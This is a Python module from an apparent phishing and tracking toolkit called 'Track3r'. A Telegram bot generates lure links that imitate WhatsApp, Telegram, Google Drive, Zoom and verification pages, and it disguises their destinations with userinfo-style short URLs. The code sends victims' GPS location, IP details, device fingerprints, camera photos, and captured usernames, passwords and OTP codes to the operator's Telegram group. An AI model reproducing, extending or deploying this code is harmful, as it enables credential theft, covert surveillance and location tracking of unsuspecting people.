import html
import os
import re
import time
import utils
import requests
from json import dumps, loads
from urllib.parse import quote

R = '\033[31m'  # red
G = '\033[32m'  # green
C = '\033[36m'  # cyan
W = '\033[0m'   # white
Y = '\033[33m'  # yellow

BASE62 = '0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz'
GROUP_ID_FILE = os.path.join(os.path.dirname(os.path.realpath(__file__)), 'logs', 'tg_group_id.txt')
TARGET_GROUP_NAME = 'Track3r'

TEMPLATE_ICONS = {
    'nearyou': '📍',
    'gdrive': '📁',
    'whatsapp': '💬',
    'whatsapp_redirect': '↪️',
    'telegram': '✈️',
    'zoom': '🎥',
    'captcha': '🤖',
    'custom_og_tags': '🔗',
}

CAMERA_TEMPLATES = [
    {'key': '9', 'name': 'Video Call Check', 'dir_name': 'cam_meeting', 'icon': '🎥'},
    {'key': 'a', 'name': 'Avatar Preview', 'dir_name': 'cam_avatar', 'icon': '🖼️'},
    {'key': 'b', 'name': 'Verification Portal', 'dir_name': 'cam_verify', 'icon': '🪪'},
]

TEMPLATE_PROMPTS = {
    0: [],
    1: [('REDIRECT', '🔗 Send the Google Drive File URL:')],
    2: [
        ('TITLE', '💬 Send the WhatsApp Group Title:'),
        ('IMAGE', '🖼️ Send the Group Image URL (300x300):'),
    ],
    3: [
        ('TITLE', '💬 Send the WhatsApp Group Title:'),
        ('IMAGE', '🖼️ Send the Group Image URL (300x300):'),
        ('REDIRECT', '🔗 Send the WhatsApp Group URL:'),
    ],
    4: [
        ('TITLE', '✈️ Send the Telegram Group Title:'),
        ('IMAGE', '🖼️ Send the Image URL (300x300):'),
        ('DESC', '📝 Send the Group Description:'),
        ('MEM_NUM', '👥 Send the Number of Members:'),
        ('ONLINE_NUM', '🟢 Send the Number of Members Online:'),
    ],
    5: [],
    6: [
        ('REDIRECT', '🔗 Send the Real Forward URL:'),
        ('DISPLAY_URL', '🎭 Send the Fake Display URL:'),
    ],
    7: [
        ('REDIRECT', '🔗 Send the Target URL (YouTube, Blog, etc.):'),
        ('SITENAME', '🌐 Send the Site Name:'),
        ('TITLE', '🏷️ Send the Title:'),
        ('IMAGE', '🖼️ Send the Image URL:'),
        ('DESC', '📝 Send the Description:'),
    ],
}


def generate_short_id(ts=None):
    """Encode creation unix timestamp into a short obfuscated Base62 ID."""
    val = int(ts if ts is not None else time.time()) ^ 0x5A3C9E21
    if val == 0:
        return '0'
    out = []
    while val > 0:
        val, rem = divmod(val, 62)
        out.append(BASE62[rem])
    return ''.join(reversed(out))

def build_branded_short_url(short_url, label, keywords):
    """
    Build the branded display form https://{Label}-{Keywords}@clck.ru/{id}
    from a real clck.ru short URL, while returning both the working link
    and the branded display link.
    """
    label = (label or '').strip()
    keywords = (keywords or '').strip()

    # Extract the short id (the last path segment)
    short_id = short_url.rstrip('/').rsplit('/', 1)[-1]

    # Sanitize label/keywords for a URL-safe userinfo segment
    safe = lambda s: re.sub(r'[^A-Za-z0-9._-]+', '-', s).strip('-') or 'track3r'
    branded = f'https://{safe(label)}-{safe(keywords)}@clck.ru/{short_id}'

    return {
        'short_id': short_id,
        'working_url': short_url,
        'branded_url': branded,
    }

def shorten_url_direct(long_url):
    """Shorten a URL using clck.ru (direct redirect without a preview page)."""
    encoded = quote(long_url, safe='')
    providers = [
        ('clck.ru', f'https://clck.ru/--?url={encoded}'),
    ]
    results = []
    for name, api in providers:
        try:
            r = requests.get(api, timeout=8)
            txt = r.text.strip()
            if r.status_code == 200 and txt.startswith(('http://', 'https://')):
                results.append((name, txt))
        except Exception:
            continue
    return results
def _esc(val):
    return html.escape(str(val if val is not None else 'Unavailable'))


def get_logs_chat_id(fallback_chat_id):
    env_gid = os.getenv('TELEGRAM_GROUP_ID') or os.getenv('TELEGRAM_LOG_GROUP_ID')
    if env_gid:
        return str(env_gid).strip()
    if os.path.isfile(GROUP_ID_FILE):
        try:
            with open(GROUP_ID_FILE, 'r') as gf:
                gid = gf.read().strip()
                if gid:
                    return gid
        except Exception:
            pass
    return str(fallback_chat_id)


def save_logs_chat_id(gid):
    try:
        os.makedirs(os.path.dirname(GROUP_ID_FILE), exist_ok=True)
        with open(GROUP_ID_FILE, 'w') as gf:
            gf.write(str(gid))
    except Exception:
        pass


def send_request(token, msg, reply_markup=None, chat_id_override=None):
    target_chat = str(chat_id_override) if chat_id_override else str(token[2])
    api_url = f'https://api.telegram.org/bot{token[0]}:{token[1]}/sendMessage'
    api_params = {
        'chat_id': target_chat,
        'text': msg,
        'parse_mode': 'HTML',
        'disable_web_page_preview': True,
    }
    if reply_markup is not None:
        api_params['reply_markup'] = dumps(reply_markup)
    try:
        rqst = requests.post(api_url, data=api_params, timeout=10)
        if rqst.status_code != 200:
            desc = rqst.text
            try:
                desc = loads(rqst.text).get('description', rqst.text)
            except Exception:
                pass
            utils.print(f'{R}[-] {C}Telegram :{W} [{rqst.status_code}] {desc}\n')
            return None
        return loads(rqst.text).get('result', {}).get('message_id')
    except Exception as exc:
        utils.print(f'{R}[-] {C}Telegram Error :{W} {exc}\n')
        return None


class TelegramBotController:
    """Interactive Telegram bot UI for Track3r by SyAM."""

    def __init__(self, token_str):
        parts = token_str.split(':')
        if len(parts) < 3:
            raise ValueError('Invalid Telegram token format. Expected token:chatId')
        self.bot_token = f'{parts[0]}:{parts[1]}'
        self.chat_id = str(parts[2])
        self.token_parts = parts
        self.offset = 0
        self.menu_msg_id = None
        self.logs_chat_id = get_logs_chat_id(self.chat_id)
        self._scan_existing_updates()

    def _api(self, method, params=None, timeout=15):
        url = f'https://api.telegram.org/bot{self.bot_token}/{method}'
        try:
            res = requests.post(url, json=params or {}, timeout=timeout)
            data = res.json()
            if res.status_code == 200:
                return data
            return data
        except Exception:
            pass
        return None

    def _check_group_chat(self, chat, notify=False):
        if not isinstance(chat, dict):
            return
        ctype = chat.get('type', '')
        title = (chat.get('title') or '').strip()
        if ctype in ('group', 'supergroup') and title.lower() == TARGET_GROUP_NAME.lower():
            gid = str(chat.get('id'))
            if gid and (gid != self.logs_chat_id or notify):
                self.logs_chat_id = gid
                save_logs_chat_id(gid)
                send_request(
                    self.token_parts,
                    f'✅ <b>Track3r Logs Group Connected</b>\n<b>Group ID:</b> <code>{gid}</code>',
                    chat_id_override=gid,
                )

    def _scan_existing_updates(self):
        data = self._api('getUpdates', {'timeout': 0}, timeout=5)
        if data and data.get('ok') and data.get('result'):
            for upd in data['result']:
                if 'message' in upd:
                    self._check_group_chat(upd['message'].get('chat'))
                elif 'my_chat_member' in upd:
                    self._check_group_chat(upd['my_chat_member'].get('chat'))
            self.offset = data['result'][-1]['update_id'] + 1

    def send(self, text, reply_markup=None):
        return send_request(self.token_parts, text, reply_markup=reply_markup)

    def edit_or_send(self, text, reply_markup=None, msg_id=None):
        """Edit an existing message in place, falling back to sendMessage if needed."""
        target_id = msg_id or self.menu_msg_id
        if target_id:
            params = {
                'chat_id': self.chat_id,
                'message_id': target_id,
                'text': text,
                'parse_mode': 'HTML',
                'disable_web_page_preview': True,
            }
            if reply_markup is not None:
                params['reply_markup'] = reply_markup
            res = self._api('editMessageText', params, timeout=10)
            if res and res.get('ok'):
                self.menu_msg_id = target_id
                return target_id
            if isinstance(res, dict) and 'not modified' in str(res.get('description', '')).lower():
                self.menu_msg_id = target_id
                return target_id
        new_id = self.send(text, reply_markup=reply_markup)
        if new_id:
            self.menu_msg_id = new_id
        return new_id

    def main_menu_markup(self):
        return {
            'inline_keyboard': [
                [
                    {'text': '🎯 Create Link', 'callback_data': 'menu:create'},
                    {'text': '🔗 Created URLs', 'callback_data': 'menu:links'},
                ],
                [
                    {'text': '✂️ Shorten URL', 'callback_data': 'menu:shorten'},
                    {'text': '📊 Status', 'callback_data': 'menu:status'},
                ],
                [
                    {'text': '📁 Recent Logs', 'callback_data': 'menu:logs'},
                ],
            ]
        }

    def link_ready_markup(self, short_id):
        return {
            'inline_keyboard': [
                [{'text': '✂️ Shorten This URL', 'callback_data': f'short:{short_id}'}],
                [
                    {'text': '🎯 Create Link', 'callback_data': 'menu:create'},
                    {'text': '🔗 Created URLs', 'callback_data': 'menu:links'},
                ],
                [
                    {'text': '📊 Status', 'callback_data': 'menu:status'},
                    {'text': '📁 Recent Logs', 'callback_data': 'menu:logs'},
                ],
            ]
        }

    def welcome_text(self):
        return (
            '⚡ <b>Track3r</b>  <i>by SyAM</i>\n\n'
            'Choose an action below to generate a link or inspect incoming logs.'
        )

    def send_welcome(self, msg_id=None, force_new=False):
        if force_new:
            new_id = self.send(self.welcome_text(), reply_markup=self.main_menu_markup())
            if new_id:
                self.menu_msg_id = new_id
            return new_id
        return self.edit_or_send(
            self.welcome_text(), reply_markup=self.main_menu_markup(), msg_id=msg_id
        )

    def category_keyboard(self):
        return {
            'inline_keyboard': [
                [{'text': '📍 Location Templates', 'callback_data': 'cat:location'}],
                [{'text': '📸 Camera Templates', 'callback_data': 'cat:camera'}],
                [{'text': '📍📸 Both (Location + Camera)', 'callback_data': 'cat:both'}],
                [{'text': '⬅️ Back to Menu', 'callback_data': 'menu:main'}],
            ]
        }

    def template_keyboard(self, templates):
        keyboard = []
        row = []
        for idx, item in enumerate(templates):
            icon = TEMPLATE_ICONS.get(item['dir_name'], '🔹')
            row.append({'text': f"{icon} {item['name']}", 'callback_data': f'tpl:{idx}'})
            if len(row) == 2:
                keyboard.append(row)
                row = []
        if row:
            keyboard.append(row)
        keyboard.append([
            {'text': '⬅️ Back', 'callback_data': 'menu:create'},
            {'text': '🏠 Main Menu', 'callback_data': 'menu:main'},
        ])
        return {'inline_keyboard': keyboard}

    def poll_once(self, timeout=20):
        """Return list of (kind, value, message_id) tuples from private DM; also detect Track3r group."""
        data = self._api(
            'getUpdates',
            {
                'offset': self.offset,
                'timeout': timeout,
                'allowed_updates': ['message', 'callback_query', 'my_chat_member'],
            },
            timeout=timeout + 5,
        )
        events = []
        if not data or not data.get('ok'):
            return events

        for upd in data.get('result', []):
            self.offset = upd['update_id'] + 1
            if 'my_chat_member' in upd:
                self._check_group_chat(upd['my_chat_member'].get('chat'))
            elif 'callback_query' in upd:
                cq = upd['callback_query']
                msg = cq.get('message', {})
                self._check_group_chat(msg.get('chat'))
                if str(msg.get('chat', {}).get('id')) == self.chat_id:
                    self._api('answerCallbackQuery', {'callback_query_id': cq['id']}, timeout=5)
                    msg_id = msg.get('message_id')
                    if msg_id:
                        self.menu_msg_id = msg_id
                    events.append(('callback', cq.get('data', ''), msg_id))
            elif 'message' in upd:
                msg = upd['message']
                text = (msg.get('text') or '').strip()
                is_link_cmd = text.lower().startswith('/link') or text.lower().startswith('/start')
                self._check_group_chat(msg.get('chat'), notify=is_link_cmd)
                if str(msg.get('chat', {}).get('id')) == self.chat_id:
                    if text:
                        events.append(('text', text, msg.get('message_id')))
        return events

    def wait_for_text_or_cancel(self):
        while True:
            events = self.poll_once(timeout=20)
            for kind, val, msg_id in events:
                if kind == 'callback' and val == 'action:cancel':
                    return None
                if kind == 'text':
                    if val.lower() in ('/cancel', 'cancel'):
                        return None
                    return val
            time.sleep(0.3)

    def camera_template_keyboard(self):
        keyboard = [
            [{'text': f"{item['icon']} {item['name']}", 'callback_data': f"cam:{item['key']}"}]
            for item in CAMERA_TEMPLATES
        ]
        keyboard.append([
            {'text': '⬅️ Back', 'callback_data': 'menu:create'},
            {'text': '🏠 Main Menu', 'callback_data': 'menu:main'},
        ])
        return {'inline_keyboard': keyboard}

    def select_template_interactive(self, templates, allow_cancel=False, msg_id=None):
        """Show category menu (Location / Camera / Both) and template picker in Telegram."""
        cat_kb = self.category_keyboard()
        tpl_kb = self.template_keyboard(templates)
        cam_kb = self.camera_template_keyboard()
        sub_back_kb = {
            'inline_keyboard': [[
                {'text': '⬅️ Back', 'callback_data': 'menu:create'},
                {'text': '🏠 Main Menu', 'callback_data': 'menu:main'},
            ]]
        }
        self.edit_or_send('🎯 <b>Select Template Category</b>', reply_markup=cat_kb, msg_id=msg_id)

        selected = None
        while selected is None:
            events = self.poll_once(timeout=20)
            for kind, val, ev_msg_id in events:
                if kind == 'callback':
                    if val == 'menu:main' and allow_cancel:
                        self.send_welcome(msg_id=ev_msg_id)
                        return None
                    if val == 'menu:create':
                        self.edit_or_send(
                            '🎯 <b>Select Template Category</b>',
                            reply_markup=cat_kb,
                            msg_id=ev_msg_id,
                        )
                    elif val == 'cat:location':
                        self.edit_or_send(
                            '📍 <b>Location Templates</b>\n\nChoose a template:',
                            reply_markup=tpl_kb,
                            msg_id=ev_msg_id,
                        )
                    elif val == 'cat:camera':
                        self.edit_or_send(
                            '📸 <b>Camera Templates</b>\n\nChoose a template:',
                            reply_markup=cam_kb,
                            msg_id=ev_msg_id,
                        )
                    elif val == 'cat:both':
                        self.edit_or_send(
                            '📍📸 <b>Both (Location + Camera) Templates</b>\n\n<i>Coming soon — merged templates will be added here.</i>',
                            reply_markup=sub_back_kb,
                            msg_id=ev_msg_id,
                        )
                    elif val.startswith('cam:'):
                        cam_key = val.split(':', 1)[1]
                        cam_item = next((c for c in CAMERA_TEMPLATES if c['key'] == cam_key), None)
                        if cam_item:
                            return cam_item
                    elif val.startswith('tpl:'):
                        try:
                            cand = int(val.split(':', 1)[1])
                            if 0 <= cand < len(templates):
                                selected = cand
                                break
                        except ValueError:
                            pass
                elif kind == 'text':
                    if val.isdigit():
                        cand = int(val)
                        if 0 <= cand < len(templates):
                            selected = cand
                            break
                    elif val.lower() in ('/start', '/menu', '/template'):
                        self.send('🎯 <b>Select Template Category</b>', reply_markup=cat_kb)
            if selected is None:
                time.sleep(0.3)

        tpl_name = templates[selected]['name']
        icon = TEMPLATE_ICONS.get(templates[selected]['dir_name'], '🔹')
        prompts = TEMPLATE_PROMPTS.get(selected, [])

        cancel_kb = {'inline_keyboard': [[{'text': '❌ Cancel', 'callback_data': 'action:cancel'}]]}
        for env_key, prompt_text in prompts:
            self.send(
                f'{icon} <b>{_esc(tpl_name)}</b>\n\n<b>{_esc(prompt_text)}</b>',
                reply_markup=cancel_kb,
            )
            answer = self.wait_for_text_or_cancel()
            if answer is None:
                self.send_welcome(force_new=True)
                return None
            os.environ[env_key] = answer

        return selected

    def shorten_url_interactive(self, prefill_url=None, msg_id=None):
        """Generate a clck.ru short URL after collecting campaign metadata."""
        cancel_kb = {
            'inline_keyboard': [
                [{'text': '❌ Cancel', 'callback_data': 'action:cancel'}]
            ]
        }

        # 1. Ask for original URL
        target_url = prefill_url

        if not target_url:
            self.edit_or_send(
                '✂️ <b>Shorten URL</b>\n\n'
                'Send the full URL to shorten '
                '(must start with http:// or https://):',
                reply_markup=cancel_kb,
                msg_id=msg_id,
            )

            while True:
                answer = self.wait_for_text_or_cancel()

                if answer is None:
                    self.send_welcome(force_new=True)
                    return

                if re.match(
                    r'^https?://[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}(:\d{1,5})?(/.*)?$',
                    answer.strip()
                ):
                    target_url = answer.strip()
                    break

                self.send(
                    '❌ Invalid URL format. Please send a valid URL.',
                    reply_markup=cancel_kb
                )

        # 2. Ask for campaign domain label
        self.send(
            '🌐 <b>Enter Custom Campaign Domain Label:</b>',
            reply_markup=cancel_kb
        )

        custom_domain = self.wait_for_text_or_cancel()

        if custom_domain is None:
            self.send_welcome(force_new=True)
            return

        # 3. Ask for campaign keywords
        self.send(
            '🔑 <b>Enter Campaign Keywords:</b>',
            reply_markup=cancel_kb
        )

        keywords = self.wait_for_text_or_cancel()

        if keywords is None:
            self.send_welcome(force_new=True)
            return

        # Attach campaign metadata as standard UTM query parameters
        from urllib.parse import urlencode
        sep = '&' if '?' in target_url else '?'
        tagged_url = (
            f'{target_url}{sep}'
            f'{urlencode({"utm_source": custom_domain.strip(), "utm_campaign": keywords.strip()})}'
        )

        # 4. Generate genuine clck.ru short URL
        try:
            encoded = quote(tagged_url, safe='')
            api_url = f'https://clck.ru/--?url={encoded}'

            response = requests.get(api_url, timeout=10)
            short_url = response.text.strip()

            if response.status_code != 200 or not short_url.startswith('https://clck.ru/'):
                raise ValueError('Invalid clck.ru response')

        except Exception:
            self.send(
                '⚠️ Could not generate the URL. Please try again later.',
                reply_markup=self.main_menu_markup()
            )
            return

        # 5. Build branded display URL: https://{Label}-{Keywords}@clck.ru/{id}
        branded = build_branded_short_url(short_url, custom_domain, keywords)

        # 6. Return generated URL with campaign info
        self.send(
            f'✂️ <b>Shortened URL</b>\n\n'
            f'<b>Original URL:</b> {_esc(target_url)}\n\n'
            f'<b>Label:</b> {_esc(custom_domain)}\n'
            f'<b>Keywords:</b> {_esc(keywords)}\n\n'
            f'<b>clck.ru:</b> {_esc(branded["branded_url"])}\n'
            f'<b>Working link:</b> {_esc(branded["working_url"])}',
            reply_markup=self.main_menu_markup()
        )


def tgram_sender(msg_type, content, token):
    json_str = dumps(content)
    json_content = loads(json_str)
    logs_target = get_logs_chat_id(token[2])
    sid = json_content.get('session_id')
    sid_tag = f'  [<code>#{_esc(sid)}</code>]' if sid else ''

    if msg_type == 'device_info':
        link_id = json_content.get('link_id')
        srv_ts = json_content.get('server_timestamp') or json_content.get('timestamp', 'N/A')
        cli_ts = json_content.get('client_timestamp')
        cli_tz = json_content.get('client_timezone')
        v_status = json_content.get('visitor_status', 'First-Time Visitor')
        v_count = json_content.get('visit_count', 1)
        lines = [
            f"Date/Time  : {srv_ts}",
        ]
        if cli_ts:
            lines.append(f"ClientTime : {cli_ts} ({cli_tz or 'UTC'})")
        if link_id:
            lines.append(f"Link ID    : {link_id}")
        lines.extend([
            f"Visitor    : {v_status} (Visit #{v_count})",
            f"Device     : {json_content.get('device_brand', 'Unknown')}",
            f"Source IP  : {json_content.get('ip', 'Unknown')} ({json_content.get('ip_version', 'N/A')})",
            f"IPv4       : {json_content.get('ipv4') or 'Unavailable'}",
            f"IPv6       : {json_content.get('ipv6') or 'Unavailable'}",
            f"SourcePort : {json_content.get('source_port') or 'Unavailable'}",
            f"OS         : {json_content.get('os', 'Not Available')}",
            f"Platform   : {json_content.get('platform', 'Not Available')}",
            f"Browser    : {json_content.get('browser', 'Not Available')}",
            f"GPU Vendor : {json_content.get('vendor', 'Not Available')}",
            f"GPU        : {json_content.get('render', 'Not Available')}",
            f"CPU Cores  : {json_content.get('cores', 'Not Available')}",
            f"RAM        : {json_content.get('ram', 'Not Available')}",
            f"Resolution : {json_content.get('wd', 'N/A')}x{json_content.get('ht', 'N/A')}",
        ])

        hardware = json_content.get('hardware')
        if isinstance(hardware, dict):
            langs = hardware.get('languages')
            langs_str = ', '.join(langs) if isinstance(langs, list) else str(langs)
            lines.extend([
                '',
                '[Hardware / Display]',
                f"Touch Pts  : {hardware.get('maxTouchPoints')}",
                f"ColorDepth : {hardware.get('colorDepth')}",
                f"PixelRatio : {hardware.get('devicePixelRatio')}",
                f"Language   : {hardware.get('language')} ({langs_str})",
                f"User-Agent : {hardware.get('userAgent')}",
            ])

        battery = json_content.get('battery')
        if isinstance(battery, dict):
            lvl = battery.get('level')
            lines.extend([
                '',
                '[Battery]',
                f"Level      : {f'{lvl}%' if lvl is not None else 'Unavailable'}",
                f"Charging   : {battery.get('charging')}",
                f"ChargeTime : {battery.get('chargingTime')} s",
                f"DischgTime : {battery.get('dischargingTime')} s",
            ])

        network = json_content.get('network')
        latency_ms = json_content.get('latency_ms')
        if isinstance(network, dict) or latency_ms is not None:
            net = network if isinstance(network, dict) else {}
            dl = net.get('downlink')
            rtt = net.get('rtt')
            lines.extend([
                '',
                '[Network]',
                f"Type       : {net.get('effectiveType')}",
                f"Downlink   : {f'{dl} Mbps (est.)' if dl is not None else 'Unavailable'}",
                f"RTT        : {f'{rtt} ms (est.)' if rtt is not None else 'Unavailable'}",
                f"SaveData   : {net.get('saveData')}",
                f"Latency    : {f'{latency_ms} ms (est.)' if latency_ms is not None else 'Unavailable'}",
            ])

        in_app = json_content.get('in_app')
        if isinstance(in_app, dict) and in_app.get('isInApp'):
            lines.extend([
                '',
                f"In-App     : {in_app.get('appName') or 'Detected'}",
            ])

        info_message = (
            f'📱 <b>Device Information</b>{sid_tag}\n'
            f'<pre>{_esc(chr(10).join(lines))}</pre>'
        )
        send_request(token, info_message, chat_id_override=logs_target)

    elif msg_type == 'ip_info':
        lines = [
            f"Continent : {json_content.get('continent')}",
            f"Country   : {json_content.get('country')}",
            f"Region    : {json_content.get('region')}",
            f"City      : {json_content.get('city')}",
            f"Org       : {json_content.get('org')}",
            f"ISP       : {json_content.get('isp')}",
            f"VPN/Proxy : {json_content.get('vpn_proxy') or 'Unknown'}",
        ]
        if json_content.get('mobile') is True:
            lines.append('Network   : Mobile / Cellular')
        if json_content.get('asn'):
            lines.append(f"ASN       : {json_content.get('asn')}")
        if json_content.get('timezone'):
            lines.append(f"Timezone  : {json_content.get('timezone')}")
        ip_message = (
            f'🌐 <b>IP Information</b>{sid_tag}\n'
            f'<pre>{_esc(chr(10).join(lines))}</pre>'
        )
        send_request(token, ip_message, chat_id_override=logs_target)

    elif msg_type == 'location':
        lat_raw = str(json_content.get('lat', ''))
        lon_raw = str(json_content.get('lon', ''))
        maps_url = json_content.get('url') or (
            f'https://www.google.com/maps/place/{lat_raw.replace(" deg", "").strip()}+{lon_raw.replace(" deg", "").strip()}'
        )
        lines = [
            f"Latitude  : {json_content.get('lat')}",
            f"Longitude : {json_content.get('lon')}",
            f"Accuracy  : {json_content.get('acc')}",
            f"Altitude  : {json_content.get('alt')}",
            f"Link      : {maps_url}",
        ]
        loc_message = (
            f'📍 <b>Location Information</b>{sid_tag}\n'
            f'<pre>{_esc(chr(10).join(lines))}</pre>\n'
            f'🗺️ <a href="{_esc(maps_url)}">Open in Google Maps</a>'
        )
        send_request(token, loc_message, chat_id_override=logs_target)

    elif msg_type == 'url':
        raw_url = json_content.get('url', '')
        url_msg = f'🗺️ <a href="{_esc(raw_url)}">Open in Google Maps</a>{sid_tag}'
        send_request(token, url_msg, chat_id_override=logs_target)

    elif msg_type == 'error':
        error_msg = f"⚠️ <b>Location Error</b>{sid_tag}: {_esc(json_content.get('error', 'Unknown error'))}"
        send_request(token, error_msg, chat_id_override=logs_target)

    elif msg_type == 'photo_notice':
        ts = json_content.get('timestamp', '')
        cam = json_content.get('camera')
        shot = json_content.get('shot')
        cam_tag = f' ({cam} {shot})' if cam and shot else (f' ({cam})' if cam else '')
        caption = f'📸 <b>Verification Photo</b>{_esc(cam_tag)}{sid_tag}\n{_esc(ts)}'
        photo_path = json_content.get('path')
        if photo_path and os.path.isfile(photo_path):
            api_url = f'https://api.telegram.org/bot{token[0]}:{token[1]}/sendPhoto'
            try:
                with open(photo_path, 'rb') as pf:
                    rqst = requests.post(
                        api_url,
                        data={
                            'chat_id': logs_target,
                            'caption': caption,
                            'parse_mode': 'HTML',
                        },
                        files={'photo': pf},
                        timeout=15,
                    )
                if rqst.status_code != 200:
                    utils.print(f'{R}[-] {C}Telegram Photo :{W} [{rqst.status_code}] {rqst.text}\n')
            except Exception as exc:
                utils.print(f'{R}[-] {C}Telegram Photo Error :{W} {exc}\n')
        else:
            notice_msg = (
                f'📸 Verification Photo{_esc(cam_tag)} was clicked but cant upload here its saved in users memory so no one can get it{sid_tag}\n'
                f'{_esc(ts)}'
            )
            send_request(token, notice_msg, chat_id_override=logs_target)

    elif msg_type == 'page_event':
        ev_name = json_content.get('event', '')
        ev_ts = json_content.get('timestamp', '')
        username = (json_content.get('username') or '').strip()
        password = (json_content.get('password') or '').strip()
        otp = (json_content.get('otp') or '').strip()

        detail_line = ''
        if ev_name == 'Sign in button clicked':
            detail_line = (
                f'USERNAME : {_esc(username)}\n'
                f'PASSWORD : {_esc(password)}\n'
            )
        elif ev_name == 'Verify OTP button clicked':
            detail_line = f'OTP : {_esc(otp)}\n'

        ev_msg = (
            f'🔔 <b>GOT NEW USER</b>{sid_tag}\n\n'
            f'{detail_line}'
            f'Event: {_esc(ev_name)}\n'
            f'Time: {_esc(ev_ts)}'
        )
        send_request(token, ev_msg, chat_id_override=logs_target)